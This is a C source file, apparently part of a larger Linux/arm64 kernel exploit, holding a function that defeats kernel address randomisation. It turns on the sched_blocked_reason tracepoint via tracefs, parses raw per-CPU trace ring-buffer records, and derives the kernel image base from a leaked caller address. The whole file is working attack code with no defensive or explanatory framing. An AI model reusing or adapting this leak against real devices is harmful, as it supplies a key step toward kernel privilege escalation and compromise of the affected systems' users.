#include "common.h"

static int tracefs_write_str(const char *path, const char *s) {
  int fd = open(path, O_WRONLY | O_CLOEXEC);
  if (fd < 0) return 0;
  size_t len = strlen(s);
  ssize_t w = write(fd, s, len);
  close(fd);
  return w == (ssize_t)len;
}

int tracefs_leak_kernel_base(uint64_t *out) {
  if (!out) return 0;
  uint32_t event_id_want = 0;
  FILE *f = fopen("/sys/kernel/tracing/events/sched/sched_blocked_reason/id", "r");
  if (f) {
    fscanf(f, "%u", &event_id_want);
    fclose(f);
  }
  if (!event_id_want) {
    event_id_want = (active_offsets && active_offsets->tracefs_event_id) ? active_offsets->tracefs_event_id : 106;
  }
  pr_info("tracefs leak: using event_id=%u\n", event_id_want);

  if (!tracefs_write_str("/sys/kernel/tracing/tracing_on", "0")) return 0;
  if (!tracefs_write_str("/sys/kernel/tracing/events/sched/sched_blocked_reason/enable", "1")) return 0;
  if (!tracefs_write_str("/sys/kernel/tracing/tracing_on", "1")) return 0;
  int tfd = open("/sys/kernel/tracing/trace", O_WRONLY | O_TRUNC | O_CLOEXEC);
  if (tfd >= 0) close(tfd);
  usleep(200000);
  system("sleep 0.2 & wait");
  sleep(1);
  tracefs_write_str("/sys/kernel/tracing/tracing_on", "0");

  int found = 0;
  uint64_t result = 0;
  long ncpu = sysconf(_SC_NPROCESSORS_ONLN);
  for (int cpu = 0; cpu < ncpu && !found; cpu++) {
    char path[128];
    snprintf(path, sizeof(path), "/sys/kernel/tracing/per_cpu/cpu%d/trace_pipe_raw", cpu);
    int fd = open(path, O_RDONLY | O_NONBLOCK | O_CLOEXEC);
    if (fd < 0) continue;
    unsigned char buf[4096];
    ssize_t n;
    while (!found && (n = read(fd, buf, sizeof(buf))) > 0) {
      if (n < 0x14) continue;
      uint64_t commit = *(uint64_t *)(buf + 8) & 0xfff;
      uint64_t end = commit + 0x10;
      if (end > (uint64_t)n) end = (uint64_t)n;
      if (commit < 4) continue;
      size_t hdr = 0x10, pay = 0x14;
      while (pay <= end) {
        uint32_t type_len = *(uint32_t *)(buf + hdr) & 0x1f;
        if (type_len == 0) hdr = pay;
        else if (type_len == 0x1f) hdr += 0xc;
        else if (type_len == 0x1e) hdr += 8;
        else {
          size_t rec_end = pay + (size_t)type_len * 4;
          if (type_len > 0x1c || rec_end > end) break;
          hdr = rec_end;
          if (type_len >= 6) {
            uint16_t event_id = *(uint16_t *)(buf + pay);
            uint64_t caller = *(uint64_t *)(buf + pay + 0x10);
            if (event_id == event_id_want && caller >= 0xffffffc008000000ULL && caller < 0xffffffc00a000000ULL) {
              uint64_t approx_off = caller & 0xffffULL;
              uint64_t base = (caller - 0xd0000ULL) & ~0xffffULL;
              if (base >= KIMAGE_TEXT_BASE && base - KIMAGE_TEXT_BASE <= 0x1f0000ULL) {
                pr_info("tracefs leak: caller=%016llx low16=%04llx -> base=%016llx\n",
                        (unsigned long long)caller, (unsigned long long)approx_off, (unsigned long long)base);
                result = base;
                found = 1;
                break;
              }
            }
          }
        }
        pay = hdr + 4;
      }
    }
    close(fd);
  }
  tracefs_write_str("/sys/kernel/tracing/events/sched/sched_blocked_reason/enable", "0");
  if (!found) {
    pr_warning("tracefs leak: no sched_blocked_reason record on any cpu\n");
    return 0;
  }
  *out = result;
  return 1;
}
